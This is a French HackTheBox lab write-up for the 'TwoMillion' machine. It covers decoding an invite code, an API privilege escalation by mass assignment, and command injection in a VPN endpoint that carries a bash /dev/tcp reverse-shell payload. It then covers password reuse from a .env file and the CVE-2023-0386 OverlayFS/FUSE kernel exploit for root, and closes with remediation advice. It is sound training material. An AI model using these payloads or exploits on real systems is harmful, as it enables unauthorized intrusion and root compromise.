# TwoMillion — HackTheBox

| | |
|---|---|
| **Plateforme** | HackTheBox |
| **OS** | Linux (Ubuntu 22.04) |
| **Difficulté** | 🟢 Easy |
| **Date** | 2026-12-19 |
| **Vecteur** | Code d'invitation (JS packé → ROT13 → base64) → API `/api/v1` : passage admin via `PUT /admin/settings/update` → injection de commande dans `POST /admin/vpn/generate` (`www-data`) → creds `.env` réutilisés (`admin`) → CVE-2023-0386 OverlayFS/FUSE → root |
| **CVE** | CVE-2023-0386 (noyau Linux, OverlayFS + FUSE : copie d'un binaire SUID contrôlé par l'utilisateur) |
| **Tags** | web · js deobfuscation · rot13 · base64 · api enumeration · broken access control · mass assignment · command injection · password reuse · kernel exploit · overlayfs |

> Remplacer `<IP>` par l'IP de ta session (change à chaque reset). Dans les sorties ci-dessous, la cible était `10.129.229.66` et mon IP VPN `10.10.14.188`.
> Ajouter `2million.htb` dans `/etc/hosts` (le port 80 redirige vers ce nom).

---

## TL;DR

Seuls SSH et un nginx sont exposés, sur une réplique de l'ancien site HackTheBox. L'inscription demande un code d'invitation : le JS packé de `/invite` révèle les routes de l'API, dont `/api/v1/invite/how/to/generate`, qui renvoie (en ROT13) la route de génération du code, lui-même encodé en base64. Une fois connecté, `GET /api/v1` liste toutes les routes, y compris celles d'admin : `PUT /api/v1/admin/settings/update` ne vérifie pas qu'on est admin et accepte `is_admin: 1`. En admin, le champ `username` de `POST /api/v1/admin/vpn/generate` est passé à une commande shell → reverse shell `www-data`. Le `.env` du site contient le mot de passe de la base, réutilisé par le compte système `admin` (user.txt). Un mail dans `/var/mail/admin` parle d'une faille OverlayFS / FUSE → CVE-2023-0386 → root.

**nmap (22, 80) → `/invite` (JS packé) → ROT13 + base64 → compte utilisateur → `GET /api/v1` → `is_admin: 1` → injection dans `username` (www-data) → `.env` → `su admin` (user) → `/var/mail/admin` → CVE-2023-0386 → root.**

---

## 1. Reconnaissance

```bash
┌──(kali㉿kali)-[~/Documents/hack]
└─$ nmap -sS -sV -sC -p- <IP>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 19:59 +0100
Nmap scan report for <IP>
Host is up (0.072s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.
Nmap done: 1 IP address (1 host up) scanned in 27.13 seconds
```

| Port | Service | Version | Piste |
|---|---|---|---|
| 22 | SSH | OpenSSH 8.9p1 (Ubuntu) | Version récente, rien d'exploitable directement → à garder pour réutiliser des creds |
| 80 | HTTP | nginx | Redirige vers `2million.htb` → surface principale |

> SSH à jour : la surface la plus prometteuse est le web.

---

## 2. Énumération web

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ whatweb http://2million.htb/
http://2million.htb/ [200 OK] Cookies[PHPSESSID], Country[RESERVED][ZZ], Email[info@hackthebox.eu], Frame, HTML5, HTTPServer[nginx], IP[10.129.229.66], Meta-Author[Hack The Box], Script, Title[Hack The Box :: Penetration Testing Labs], X-UA-Compatible[IE=edge], YouTube, nginx
```

- Cookie `PHPSESSID` → backend **PHP**. Le site est une copie de l'ancienne plateforme HackTheBox (inscription sur invitation).

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ gobuster dir -u http://2million.htb -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt --exclude-length 162
[...]
home                 (Status: 302) [Size: 0] [--> /]
login                (Status: 200) [Size: 3704]
register             (Status: 200) [Size: 4527]
api                  (Status: 401) [Size: 0]
logout               (Status: 302) [Size: 0] [--> /]
404                  (Status: 200) [Size: 1674]
0404                 (Status: 200) [Size: 1674]
invite               (Status: 200) [Size: 3859]
```

- `--exclude-length 162` : la page d'erreur par défaut fait 162 octets, on l'exclut pour ne pas noyer les résultats.
- `/api` répond **401** → une API existe mais demande d'être authentifié.
- `/invite` → page de saisie du code d'invitation, nécessaire pour `/register`.

---

## 3. Code d'invitation — JS packé → ROT13 → base64

### Le JS de `/invite`

La page `/invite` charge un script (`/js/inviteapi.min.js`) **packé** :

```js
eval(function(p, a, c, k, e, d) { [...] }('1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}', 24, 24, 'response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify'.split('|'), 0, {}))
```

Une fois dépacké (remplacer `eval` par `console.log`, ou un unpacker en ligne) :

```js
function verifyInviteCode(code) {
  var formData = {"code": code};
  $.ajax({type: "POST", dataType: "json", data: formData,
    url: '/api/v1/invite/verify',
    success: function(response){ console.log(response) },
    error:   function(response){ console.log(response) }})
}
function makeInviteCode() {
  $.ajax({type: "POST", dataType: "json",
    url: '/api/v1/invite/how/to/generate',
    success: function(response){ console.log(response) },
    error:   function(response){ console.log(response) }})
}
```

- Deux routes : `/api/v1/invite/verify` et `/api/v1/invite/how/to/generate`. Le nom de la seconde dit littéralement « comment générer ».
- Les mots en clair à la fin du `eval` (`api/v1`, `invite`, `how`, `to`, `generate`…) donnent déjà les routes sans même dépacker.

### ROT13

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate
{"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb \/ncv\/i1\/vaivgr\/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."}

┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ echo 'Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr' | tr 'A-Za-z' 'N-ZA-Mn-za-m'
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

- Le champ `enctype: ROT13` donne la méthode. Sinon, ça se devine : mots courts (`gb` = to, `n` = a), structure de phrase anglaise conservée → chiffrement par décalage.

### base64

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s -X POST http://2million.htb/api/v1/invite/generate
{"0":200,"success":1,"data":{"code":"TUs4VEwtTEhDUk0tVkpRWE0tRTFNWFk=","format":"encoded"}}

┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ echo 'TUs4VEwtTEhDUk0tVkpRWE0tRTFNWFk=' | base64 -d
MK8TL-LHCRM-VJQXM-E1MXY
```

- `format: encoded`, chaîne terminée par `=` et uniquement `A-Z a-z 0-9 + /` → signature du **base64**.
- Le code décodé se colle sur `/invite`, puis inscription sur `/register` (ici `test` / `test@test.com`) et connexion sur `/login` → on récupère un cookie `PHPSESSID` authentifié.

---

## 4. API — énumération des routes et passage admin

### Liste des routes

Authentifié, `GET /api/v1` renvoie la liste complète des routes, **y compris celles d'admin** :

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s http://2million.htb/api/v1 -b 'PHPSESSID=<COOKIE>' | jq
```

| Méthode | Route | Description |
|---|---|---|
| GET | `/api/v1` | Route List |
| GET | `/api/v1/invite/how/to/generate` | Instructions on invite code generation |
| GET | `/api/v1/invite/generate` | Generate invite code |
| GET | `/api/v1/invite/verify` | Verify invite code |
| GET | `/api/v1/user/auth` | Check if user is authenticated |
| GET | `/api/v1/user/vpn/generate` | Generate a new VPN configuration |
| GET | `/api/v1/user/vpn/regenerate` | Regenerate VPN configuration |
| GET | `/api/v1/user/vpn/download` | Download OVPN file |
| POST | `/api/v1/user/register` | Register a new user |
| POST | `/api/v1/user/login` | Login with existing user |
| GET | `/api/v1/admin/auth` | Check if user is admin |
| **POST** | **`/api/v1/admin/vpn/generate`** | **Generate VPN for specific user** |
| **PUT** | **`/api/v1/admin/settings/update`** | **Update user settings** |

### `PUT /api/v1/admin/settings/update` → `is_admin: 1`

**La faille :** la route est censée être réservée aux admins, mais elle ne vérifie que la session, pas le rôle (**broken access control**). En plus, elle laisse l'utilisateur modifier lui-même son champ `is_admin` (**mass assignment**). Les messages d'erreur donnent les paramètres attendus un par un :

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<COOKIE>" -H "Content-Type: application/json" -d '{}'
{"status":"danger","message":"Missing parameter: email"}

┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<COOKIE>" -H "Content-Type: application/json" -d '{"email":"test@test.com"}'
{"status":"danger","message":"Missing parameter: is_admin"}

┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<COOKIE>" -H "Content-Type: application/json" -d '{"email":"test@test.com", "is_admin":1}'
{"id":13,"username":"test","is_admin":1}
```

- Vérification possible avec `GET /api/v1/admin/auth` → `{"message":true}`.

---

## 5. Accès initial — injection de commande dans `/admin/vpn/generate` (`www-data`)

**Vecteur :** le `username` envoyé à `POST /api/v1/admin/vpn/generate` est concaténé dans une commande shell (génération du `.ovpn`) sans échappement.

Test dans Burp Repeater :

```http
POST /api/v1/admin/vpn/generate HTTP/1.1
Host: 2million.htb
Cookie: PHPSESSID=<COOKIE>
Content-Type: application/json
Content-Length: 25

{"username":"test; id #"}
```

```http
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/html; charset=UTF-8

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

- `;` termine la commande d'origine, `id` s'exécute, `#` commente le reste de la ligne (les arguments ajoutés après le username).

### Reverse shell

```bash
┌──(kali㉿kali)-[~/nmap/Twomillion]
└─$ nc -lvnp 4444
```

Corps de la requête :

```json
{"username":"test; bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1' #"}
```

```bash
listening on [any] 4444 ...
connect to [10.10.14.188] from (UNKNOWN) [10.129.229.66] 57528
bash: cannot set terminal process group (1095): Inappropriate ioctl for device
bash: no job control in this shell
www-data@2million:~/html$ ls
Database.php
Router.php
VPN
assets
controllers
css
fonts
images
index.php
js
views
```

- **J'atterris en tant que :** `www-data` (⚠️ pas root), dans `/var/www/html`.
- **Stabilisation :** `python3 -c 'import pty;pty.spawn("/bin/bash")'`, puis `Ctrl+Z`, `stty raw -echo; fg`.

---

## 6. Utilisateur — creds du `.env` réutilisés (`admin`)

Un `ls -la` du webroot montre un fichier caché `.env` :

```bash
www-data@2million:~/html$ ls -la /var/www/html
total 56
drwxr-xr-x 10 root root 4096 Dec 19 16:40 .
drwxr-xr-x  3 root root 4096 Jun  6  2023 ..
-rw-r--r--  1 root root   87 Jun  2  2023 .env
-rw-r--r--  1 root root 1237 Jun  2  2023 Database.php
-rw-r--r--  1 root root 2787 Jun  2  2023 Router.php
[...]

www-data@2million:~/html$ cat /var/www/html/.env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

- Le compte de la base s'appelle `admin`, comme l'utilisateur système `admin` (uid 1000, cf. `/etc/passwd` / `/home`) → tester la **réutilisation du mot de passe**.

```bash
www-data@2million:~/html$ su admin
Password: SuperDuperPass123
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

admin@2million:~$ id
uid=1000(admin) gid=1000(admin) groups=1000(admin)
```

- Marche aussi en SSH : `ssh admin@2million.htb` (plus confortable, et nécessaire pour l'exploit root qui demande deux terminaux).

**Flag user :** `/home/admin/user.txt` (non publié — règle HTB).

---

## 7. Énumération post-accès — le mail `/var/mail/admin`

Après la checklist habituelle (`sudo -l`, SUID, capabilities), la piste vient du courrier de `admin` :

```bash
admin@2million:~$ cat /var/mail/admin
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Cc: g0blin <g0blin@2million.htb>
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700
Message-ID: <9876543210@2million.htb>
X-Mailer: ThunderMail Pro 5.2

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
```

- Indice : « Linux kernel CVE… **OverlayFS / FUSE** » en 2023, OS pas mis à jour → **CVE-2023-0386**.
- Vérifier le noyau avec `uname -a` : un 5.15 Ubuntu antérieur au correctif (début 2023) est vulnérable.

**Piste retenue :** exploit noyau CVE-2023-0386.

---

## 8. Élévation de privilèges — CVE-2023-0386 (OverlayFS / FUSE)

**La faille :** quand OverlayFS « remonte » (copy-up) un fichier de la couche basse vers la couche haute, le noyau conserve son propriétaire et ses bits SUID sans vérifier que cet uid existe dans le namespace courant. Si la couche basse est un système de fichiers **FUSE** contrôlé par l'utilisateur, on peut y présenter un binaire appartenant à root avec le bit SUID. Le copy-up le recopie tel quel sur le vrai disque → un binaire **SUID root** que l'on contrôle.

### Transfert et compilation

PoC utilisé : dépôt public `CVE-2023-0386` (binaires `fuse`, `exp`, `gc`, dossier `ovlcap/`), cloné sur Kali puis envoyé sur la cible :

```bash
# Kali
zip -r cve.zip CVE-2023-0386
scp cve.zip admin@2million.htb:/tmp/

# cible (admin)
cd /tmp && unzip cve.zip && cd CVE-2023-0386 && make all
```

### Exploitation (deux sessions SSH en `admin`)

**Terminal 1** : monter le système de fichiers FUSE qui sert le faux binaire SUID (`gc`) :

```bash
admin@2million:/tmp/CVE-2023-0386$ ./fuse ./ovlcap/lower ./gc
[+] len of gc: 0x3ee0
[+] readdir
[+] getattr_callback
/file
[+] open_callback
/file
[+] read buf callback
offset 0
size 16384
path /file
[+] open_callback
/file
[+] open_callback
/file
[+] ioctl callback
path /file
cmd 0x80086601
```

**Terminal 2** : monter l'OverlayFS par-dessus, déclencher le copy-up, puis lancer le binaire SUID obtenu :

```bash
admin@2million:/tmp/CVE-2023-0386$ ./exp
uid:1000 gid:1000
[+] mount success
total 8
drwxrwxr-x 1 root   root     4096 Dec 19 17:03 .
drwxrwxr-x 6 root   root     4096 Dec 19 17:03 ..
-rwsrwxrwx 1 nobody nogroup 16096 Jan  1  1970 file
[+] exploit success!
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.
```

- `exp` lance un shell via le binaire SUID : vérifier avec `id` → `uid=0(root)`.

**Résultat :** shell **root**.

**Flag root :** `/root/root.txt` (non publié)

> **Pourquoi ça marche :** `fuse` expose un fichier qui se déclare root + SUID ; `exp` crée un OverlayFS dont la couche basse est ce montage FUSE, et provoque le copy-up du fichier vers la couche haute (vrai disque). Le noyau vulnérable recopie propriétaire et bits SUID sans contrôle → `/tmp/.../upper/file` est un vrai SUID root exécutable par nous.

---

## 9. Remédiation

- **API :** vérifier le rôle côté serveur sur toutes les routes `/admin/*` (pas seulement la session) ; ne jamais laisser l'utilisateur modifier `is_admin` (liste blanche des champs modifiables) ; ne pas exposer la liste des routes admin à un utilisateur normal.
- **Injection de commande :** ne pas passer d'entrée utilisateur à un shell (`exec`/`system`) ; valider le `username` (regex stricte) et utiliser `escapeshellarg()` ou mieux une API sans shell.
- **Secrets :** ne pas réutiliser le mot de passe de la base pour un compte système ; `.env` hors du webroot et lisible seulement par le service.
- **Noyau :** appliquer les mises à jour (correctif CVE-2023-0386, comme le demandait le mail) ; restreindre les user namespaces non privilégiés si non nécessaires.
- Le « security through obscurity » (JS packé, ROT13, base64) ne protège rien : ce sont des encodages, pas du chiffrement.

---

## 10. Leçons / compétences

- JS packé `eval(function(p,a,c,k,e,d)…)` : remplacer `eval` par `console.log` pour le lire ; les mots en clair à la fin trahissent déjà les routes.
- Reconnaître les encodages : `enctype`, mots courts conservés → ROT13 ; `=` final + alphabet `A-Za-z0-9+/` → base64.
- Une API qui répond 401 sur `/api` : une fois authentifié, toujours requêter la racine (`/api/v1`) pour lister les routes.
- Les messages d'erreur verbeux (`Missing parameter: …`) guident jusqu'au bon payload.
- Mass assignment : tenter d'ajouter des champs sensibles (`is_admin`, `role`) dans les requêtes de mise à jour.
- Injection de commande : `; cmd #` pour terminer la commande d'origine et commenter la suite.
- Toujours `ls -la` le webroot : `.env`, `config.php`, `Database.php` contiennent des creds → les tester sur les utilisateurs système (`su`, SSH).
- Lire `/var/mail/<user>` : sur HTB, c'est souvent l'indice de privesc.
- Exploit noyau à deux terminaux → passer en SSH plutôt que de rester dans le reverse shell.

---

## Références

- CVE-2023-0386 — noyau Linux, OverlayFS / FUSE, copy-up de fichiers SUID (NVD : https://nvd.nist.gov/vuln/detail/CVE-2023-0386)
- PoC : dépôt `CVE-2023-0386` (`fuse` / `exp` / `gc`)
- Fiches outil liées : [linux-privesc](../outils/linux-privesc.md) · [reverse-shells](../outils/reverse-shells.md) · [burp](../outils/burp.md) · [gobuster](../outils/gobuster.md)
